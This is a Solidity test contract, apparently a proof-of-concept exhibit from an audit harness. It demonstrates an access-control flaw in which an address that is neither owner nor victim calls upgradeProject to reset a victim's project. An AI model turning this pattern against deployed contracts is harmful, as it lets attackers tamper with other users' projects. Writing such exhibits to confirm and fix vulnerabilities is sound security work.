// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L02_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xA77AC);

    function _victimSetup() internal returns (bytes32 reqID) {
        vm.prank(victim);
        reqID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // 1. Victim creates a project and a deployment request (normal use).
        bytes32 reqID = _victimSetup();
        assertTrue(reqID != bytes32(0), "victim deployment request failed");

        // 2. Attacker (not owner, not victim) resets the victim's project.
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")), projectId
        );
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: attacker could not call upgradeProject");

        // 3. Direct attacker call must also succeed on vulnerable code and revert
        //    once upgradeProject is restricted to the owner.
        vm.prank(attacker);
        blueprint.upgradeProject(projectId);
    }
}
